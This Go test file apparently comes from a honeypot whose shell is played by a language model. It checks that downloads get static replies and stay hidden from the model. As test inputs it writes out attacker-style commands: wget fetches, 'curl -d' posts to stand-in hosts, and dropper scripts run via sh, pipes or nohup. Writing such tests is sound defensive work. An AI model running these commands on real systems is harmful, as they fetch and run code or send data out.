package plugins

import (
	"context"
	"fmt"
	"regexp"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/parser"
	"github.com/harperaa/gideon/v3/internal/shell/shelltest"
	"github.com/harperaa/gideon/v3/internal/tracer"
	logtest "github.com/sirupsen/logrus/hooks/test"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// The chain needs no call, and leaves the same file for every later command.
func TestShellAnswers_DownloadChain(t *testing.T) {
	for _, content := range append(shelltest.Refusals(), shelltest.Prose) {
		for _, user := range []string{"root", "admin"} {
			model, svc := llmShell(t)
			model.set(content, false)
			answers := NewShellAnswers(svc, "ssh", visitor, user, true)
			for i, command := range shelltest.Chain() {
				output, source := reply(answers, svc, command)
				assert.Equal(t, tracer.ReplyStatic, source, command)
				assert.Equal(t, i == 3, output != "", command)
				assert.Zero(t, answers.Result().Status, command)
				assert.Equal(t, i == 3, answers.delay > 0, "only the download takes time")
			}
			assert.Zero(t, model.calls())
			output, source := reply(answers, svc, "ps aux")
			assert.Equal(t, "bash: /usr/bin/ps: Permission denied", output)
			assert.Equal(t, tracer.ReplyRefusal, source)
			assert.Equal(t, 1, model.calls())
		}
	}
}

// Everybody sees the same size behind a URL.
func TestShellAnswers_DownloadSize(t *testing.T) {
	_, svc := llmShell(t)
	size := func(source, user, protocol string) string {
		answers := NewShellAnswers(svc, protocol, source, user, true)
		output, _ := reply(answers, svc, "cd /tmp; wget -q "+shelltest.URL+" -O sample; wc -c < sample")
		return output
	}
	first := size(visitor, "root", "ssh")
	assert.Regexp(t, `^[0-9]{3,4}$`, first)
	assert.Equal(t, first, size(visitor, "root", "ssh"), "another session")
	assert.Equal(t, first, size(visitor, "admin", "telnet"), "another user")
	assert.Equal(t, first, size(otherVisitor, "admin", "ssh"), "another visitor")
}

func TestShellAnswers_UnclearDownload(t *testing.T) {
	model, svc := llmShell(t)
	model.set(shelltest.Prose, false)
	answers := NewShellAnswers(svc, "ssh", visitor, "root", false)
	command := "wget -b " + shelltest.URL
	output, source := reply(answers, svc, command)
	assert.Equal(t, forkError, output)
	assert.Equal(t, tracer.ReplyFallback, source)
	assert.Equal(t, 254, answers.Result().Status)
	assert.GreaterOrEqual(t, answers.delay, 150*time.Millisecond)
	assert.LessOrEqual(t, answers.delay, 600*time.Millisecond)
	assert.Zero(t, model.calls())

	// The operator can still leave everything to the model.
	model.set("model-answer", false)
	svc.Plugin.StaticAnswers = parser.StaticAnswersNever
	output, source = single(svc, visitor, command)
	assert.Equal(t, "model-answer", output)
	assert.Equal(t, tracer.ReplyModel, source)
}

func TestShellAnswers_Unmatched(t *testing.T) {
	model, svc := llmShell(t)
	svc.Commands[0].Regex = regexp.MustCompile("^ls$")
	for _, tt := range []struct {
		command, output, source string
		status                  int
	}{
		{"whoami", "root", tracer.ReplyStatic, 0},
		{"unknown -x", "bash: unknown: command not found", tracer.ReplyFallback, 127},
		{"ps aux", forkError, tracer.ReplyFallback, 254},
	} {
		answers := NewShellAnswers(svc, "ssh", visitor, "root", false)
		output, source := answers.Unmatched(tt.command)
		assert.Equal(t, tt.output, output)
		assert.Equal(t, tt.source, source)
		assert.Equal(t, tt.status, answers.Result().Status, tt.command)
	}
	assert.Zero(t, model.calls())

	without := NewShellAnswers(parser.GideonServiceConfiguration{}, "ssh", visitor, "root", false)
	assert.False(t, without.UsesModel())
	output, source := without.Unmatched("x")
	assert.Equal(t, "bash: x: command not found", output)
	assert.Empty(t, source)
}

// One address can only keep a few replies waiting. Others do not notice.
func TestShellAnswers_PauseLimit(t *testing.T) {
	const source = "192.0.2.77"
	waiting, release := make(chan struct{}), make(chan struct{})
	var wg sync.WaitGroup
	for range maxPauses {
		wg.Add(1)
		go func() {
			defer wg.Done()
			(&ShellAnswers{source: source, delay: time.Second}).Pause(func(time.Duration) {
				waiting <- struct{}{}
				<-release
			})
		}()
	}
	for range maxPauses {
		<-waiting
	}
	count := 0
	pause := func(source string) {
		answers := &ShellAnswers{source: source, delay: time.Second}
		answers.Pause(func(delay time.Duration) {
			count++
			assert.Equal(t, time.Second, delay)
		})
		assert.Zero(t, answers.delay)
		answers.Pause(func(time.Duration) { t.Error("there is nothing to wait for") })
	}
	pause(source)
	assert.Zero(t, count)
	pause("192.0.2.78")
	assert.Equal(t, 1, count)
	close(release)
	wg.Wait()
	pause(source)
	assert.Equal(t, 2, count)
	pausesMu.Lock()
	defer pausesMu.Unlock()
	assert.NotContains(t, pauses, source)
}

func TestOutOfCharacter_Prose(t *testing.T) {
	for _, protocol := range []tracer.Protocol{tracer.SSH, tracer.TELNET} {
		for _, command := range []string{"ls -la", "ps aux", "df -h", "unknown", "chmod +x a"} {
			assert.True(t, outOfCharacter(protocol, command, shelltest.Prose), command)
			for _, refusal := range shelltest.Refusals() {
				assert.True(t, outOfCharacter(protocol, command, refusal), command)
			}
		}
		assert.False(t, outOfCharacter(protocol, "cat notes.txt", shelltest.Prose), "a file can say anything")
	}
	assert.False(t, outOfCharacter(tracer.TCP, "ls", shelltest.Prose))
	for _, refusal := range shelltest.Refusals() {
		assert.True(t, outOfCharacter(tracer.SSH, "cat /srv/x.sh", refusal))
	}
	require.Len(t, shelltest.Refusals(), 6)
	assert.True(t, strings.Contains(shelltest.Refusals()[3], "\u2019"))
}

// However a download is written, the model does not see it.
func TestShellAnswers_HiddenDownload(t *testing.T) {
	model, svc := llmShell(t)
	model.set(shelltest.Prose, false)
	svc.Commands[0].Regex = regexp.MustCompile("(?s)^(.*)$") // also several lines
	check := func(answers *ShellAnswers, command string) {
		t.Helper()
		output, source := reply(answers, svc, command)
		assert.Contains(t, []string{tracer.ReplyStatic, tracer.ReplyFallback}, source, command)
		for _, leak := range shelltest.Leaks() {
			assert.NotContains(t, output, leak, command)
		}
		assert.Zero(t, model.calls(), command)
	}
	for _, command := range shelltest.Hidden() {
		check(NewShellAnswers(svc, "ssh", visitor, "root", false), command)
		check(NewShellAnswers(svc, "telnet", visitor, "admin", true), command)
	}

	// The script is written by one command, and started by another.
	for i, write := range []string{
		"cat > /tmp/%s <<EOF\nwget " + shelltest.URL + "\nEOF",
		"cat > /tmp/%s <<'EOF'\n#!/bin/sh\ncurl -d x=1 " + shelltest.URL + "\nEOF",
		"echo 'wget -b " + shelltest.URL + "' > /tmp/%s",
		"tee /tmp/%s <<EOF\nwget -b " + shelltest.URL + "\nEOF",
		"cat > /tmp/%s <<EOF\n" + strings.Repeat("# a long remark\n", 3000) + "wget -b " + shelltest.URL + "\nEOF",
	} {
		name := fmt.Sprintf("script%d.sh", i)
		answers := NewShellAnswers(svc, "ssh", visitor, "root", true)
		for _, command := range []string{
			fmt.Sprintf(write, name), "chmod +x /tmp/" + name, "/tmp/" + name, "sh /tmp/" + name, "cat /tmp/" + name + " | sh", "sh < /tmp/" + name, "cd /tmp", "./" + name, "nohup ./" + name + " > /dev/null 2>&1 &",
		} {
			check(answers, command)
		}
	}
}

// The model does not see a download later either, while it still sees the rest.
func TestShellAnswers_HistoryWithoutDownloads(t *testing.T) {
	model, svc := llmShell(t)
	model.set("model-answer", false)
	svc.Commands[0].Regex = regexp.MustCompile("(?s)^(.*)$")
	for _, never := range []bool{false, true} {
		if never {
			svc.Plugin.StaticAnswers = parser.StaticAnswersNever
		}
		answers := NewShellAnswers(svc, "ssh", "192.0.2.62", "root", true)
		var history []Message
		for _, command := range []string{
			"ls /srv/first", "cd /tmp && wget " + shelltest.URL, "wget http://192.0.2.10:80/other.bin", "curl -d x=1 192.0.2.11/form",
			"cat > a.sh <<EOF\nwget -b " + shelltest.URL + "\nEOF", "cat a.sh", "sh a.sh", "rm a.sh", "echo 192.0.2.10/other.bin", "which wget", "ls -l loader.sh",
		} {
			output, _ := answers.Reply(context.Background(), svc.Commands[0], command, history)
			history = append(history, Message{Role: USER.String(), Content: command}, Message{Role: ASSISTANT.String(), Content: output})
		}
		before := slices.Clone(history)
		answers.Reply(context.Background(), svc.Commands[0], "ls /srv/last", history)
		assert.Equal(t, before, history, "the history itself stays")
		model.mu.Lock()
		last := fmt.Sprint(model.prompts[len(model.prompts)-1])
		model.mu.Unlock()
		for _, kept := range []string{"ls /srv/first", "which wget", "ls -l loader.sh", "ls /srv/last"} {
			assert.Contains(t, last, kept)
		}
		for _, text := range []string{shelltest.URL, "other.bin", "192.0.2.11/form", "sh a.sh", "wget -b"} {
			assert.Equal(t, never, strings.Contains(last, text), "%s in the request", text)
		}
	}
}

// Commands can end anywhere. Nothing of them gets into the log.
func TestShellAnswers_EveryPrefix(t *testing.T) {
	hook := logtest.NewGlobal()
	defer hook.Reset()
	_, svc := llmShell(t)
	for _, seed := range slices.Concat(shelltest.Broken(), shelltest.Seeds(), shelltest.Chain()) {
		answers := NewShellAnswers(svc, "ssh", visitor, "root", true)
		for end := range len(seed) + 1 {
			for _, suffix := range []string{"", `"`, "'", "`", "$(", "${", "$((", ")", "}"} {
				_, source := answers.Unmatched(seed[:end] + suffix)
				require.NotEmpty(t, source)
			}
		}
	}
	assert.Empty(t, hook.AllEntries(), "every command was worked out")
}

// An answer that nobody waited for says nothing about the command.
func TestShellAnswers_Cancelled(t *testing.T) {
	model, svc := llmShell(t)
	model.set("model-answer", false)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	const source = "192.0.2.61"
	answers := NewShellAnswers(svc, "ssh", source, "root", true)
	output, replySource := answers.Reply(ctx, svc.Commands[0], "unknown -x", nil)
	assert.Equal(t, "bash: unknown: command not found", output)
	assert.Equal(t, tracer.ReplyFallback, replySource)
	output, replySource = single(svc, source, "unknown -x")
	assert.Equal(t, "model-answer", output)
	assert.Equal(t, tracer.ReplyModel, replySource)
}
